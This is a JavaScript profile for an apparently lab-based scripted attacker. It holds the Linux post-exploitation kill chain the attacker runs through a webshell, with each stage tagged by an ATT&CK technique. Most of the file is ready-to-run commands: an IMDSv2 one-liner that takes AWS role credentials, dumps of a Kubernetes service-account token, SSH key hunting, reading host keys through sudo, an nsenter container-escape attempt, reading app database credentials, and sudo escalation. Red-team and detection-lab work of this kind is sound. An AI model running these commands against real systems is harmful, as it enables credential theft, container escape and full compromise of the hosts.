// Linux target profile for the deterministic (scripted) attacker.
//
// Holds the OS-specific post-exploitation command sequences the scripted runner
// (../scripted.js) drives after it has RCE. This profile reproduces the exact
// Linux kill chain the lab has always run (k8s + Ubuntu-VM ports) — moving the
// commands out of scripted.js is what lets the SAME runner also target Windows
// (see ./windows.js). Selected via TARGET_OS in ../config.js.
//
// Shape (shared with windows.js):
//   execution   { stage, detail, steps }          confirm RCE
//   discovery   [{ stage, detail, steps }]         enumerate the foothold
//   recon       [{ stage, detail, steps }]         deeper, OS-specific recon
//   credential  { stage, detail, steps }           read the app's DB creds
//   privesc     { stage, detail, steps }            prove escalation
// where steps = [{ label, cmd }] run through the webshell (/bin/sh -c).

import { PATHS } from "../config.js";

// EC2/EKS instance-metadata theft (IMDSv2). Kept as one shell one-liner so it
// runs in a single webshell round-trip.
const IMDS = [
  'TOKEN=$(curl -s -m 3 -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 300");',
  'echo "IMDSv2 token: ${TOKEN:+acquired}";',
  'ROLE=$(curl -s -m 3 -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>&1);',
  'echo "role: $ROLE";',
  'curl -s -m 3 -H "X-aws-ec2-metadata-token: $TOKEN" "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE" 2>&1',
].join(" ");

export default {
  name: "linux",

  execution: {
    stage: "Execution (T1059)",
    detail: "Running commands through the webshell",
    steps: [
      { label: "id", cmd: "id" },
      { label: "uname", cmd: "uname -a" },
    ],
  },

  discovery: [
    {
      stage: "Discovery (T1082/T1057/T1016/T1083)",
      detail: "Enumerating the compromised container",
      steps: [
        { label: "whoami", cmd: "whoami" },
        { label: "hostname", cmd: "hostname" },
        { label: "os", cmd: "cat /etc/os-release 2>/dev/null | head -2" },
        { label: "local users", cmd: "cat /etc/passwd" },
        { label: "processes", cmd: "ps -ef 2>/dev/null || ps aux 2>/dev/null" },
        { label: "interfaces", cmd: "ip -br a 2>/dev/null || ifconfig 2>/dev/null" },
        { label: "listening ports", cmd: "ss -tunlp 2>/dev/null || netstat -tunlp 2>/dev/null" },
        { label: "env (may leak secrets)", cmd: "env" },
        { label: "sudo rights", cmd: "sudo -n -l 2>&1" },
        {
          label: "k8s serviceaccount",
          cmd: "ls -la /var/run/secrets/kubernetes.io/serviceaccount/ 2>&1; head -c 32 /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null",
        },
      ],
    },
    {
      stage: "Credential Access — Cloud IMDS (T1552.005)",
      detail: "Trying to steal cloud credentials from 169.254.169.254",
      steps: [{ label: "imds", cmd: IMDS }],
    },
  ],

  // Deeper recon after the cloud-IAM enumeration stage (which scripted.js runs
  // between `discovery` and `recon`, Linux-only, via enumerateCloudIam()).
  recon: [
    {
      stage: "Container Escape recon (T1611)",
      detail: "Probing for a way out of the container onto the node",
      steps: [
        { label: "container check", cmd: "cat /proc/1/cgroup 2>&1 | head -3" },
        { label: "effective caps", cmd: "grep -i capeff /proc/self/status 2>&1" },
        { label: "exposed sockets", cmd: "ls -la /var/run/docker.sock /run/containerd/containerd.sock 2>&1" },
        { label: "host mounts", cmd: "mount 2>/dev/null | grep -Ei 'docker|kubelet|host' | head; ls -la /host 2>&1 | head -3" },
        { label: "host disks", cmd: "fdisk -l 2>&1 | head -5" },
        { label: "nsenter escape attempt", cmd: "nsenter --target 1 --mount --uts --ipc --net --pid -- id 2>&1 | head -2" },
      ],
    },
    {
      stage: "Credential Access — SSH keys (T1552.004)",
      detail: "Hunting for SSH private keys / known hosts",
      steps: [
        { label: "find private keys", cmd: "find / -maxdepth 5 \\( -name id_rsa -o -name id_ed25519 -o -name '*.pem' \\) 2>/dev/null | head" },
        { label: "user ssh", cmd: "cat ~/.ssh/id_rsa ~/.ssh/id_ed25519 ~/.ssh/known_hosts ~/.ssh/authorized_keys 2>&1 | head" },
        { label: "root ssh (via sudo)", cmd: "sudo cat /root/.ssh/id_rsa 2>&1 | head; sudo ls -la /root/.ssh 2>&1" },
        { label: "host keys (via sudo)", cmd: "sudo cat /etc/ssh/ssh_host_ed25519_key 2>&1 | head -2" },
      ],
    },
  ],

  credential: {
    stage: "Credential Access (T1552.001)",
    detail: "Reading DB credentials from the app config",
    steps: [{ label: "app config", cmd: `cat ${PATHS.appProperties}` }],
  },

  privesc: {
    stage: "Privilege Escalation (T1548.003)",
    detail: "tomcat -> root via passwordless sudo",
    steps: [{ label: "sudo id", cmd: "sudo id" }],
  },
};
